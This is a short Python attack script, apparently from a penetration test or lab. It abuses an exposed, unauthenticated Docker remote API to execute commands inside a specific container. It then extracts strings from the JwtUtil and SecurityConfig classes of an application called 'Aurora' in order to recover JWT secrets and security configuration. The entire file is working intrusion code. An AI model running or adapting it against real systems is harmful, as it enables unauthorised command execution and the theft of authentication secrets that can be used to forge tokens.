#!/usr/bin/env python3
"""Extract JWT util and config from Aurora"""
import os
import json, urllib.request, re, time

BASE = os.environ.get("DOCKER_API_BASE", "http://127.0.0.1:2375")
cid = "47bf6cb482b7"

def run(cmd):
    e = json.loads(urllib.request.urlopen(urllib.request.Request(
        BASE + f"/containers/{cid}/exec",
        data=json.dumps({"Cmd": cmd, "AttachStdout": True}).encode(),
        method="POST",
        headers={"Content-Type": "application/json"}
    ), timeout=15).read())["Id"]
    time.sleep(0.3)
    raw = urllib.request.urlopen(urllib.request.Request(
        BASE + f"/exec/{e}/start",
        data=json.dumps({"Detach": False, "Tty": False}).encode(),
        method="POST",
        headers={"Content-Type": "application/json"}
    ), timeout=15).read()
    out = []
    while len(raw) > 8:
        pl = int.from_bytes(raw[4:8], "big")
        out.append(raw[8:8+pl].decode("utf-8", "replace"))
        raw = raw[8+pl:]
    return "".join(out)

for path, label in [
    ("BOOT-INF/classes/com/target/aurora/util/JwtUtil.class", "JwtUtil"),
    ("BOOT-INF/classes/com/target/aurora/config/SecurityConfig.class", "SecurityConfig"),
]:
    raw = run(["unzip", "-p", "/app/app.jar", path])
    if raw and "caution" not in raw[:20] and len(raw) > 100:
        strings = sorted(set(re.findall(r'[\x20-\x7e]{4,}', raw)))
        print(f"=== {label} ===")
        for s in strings:
            print(s)
        print()
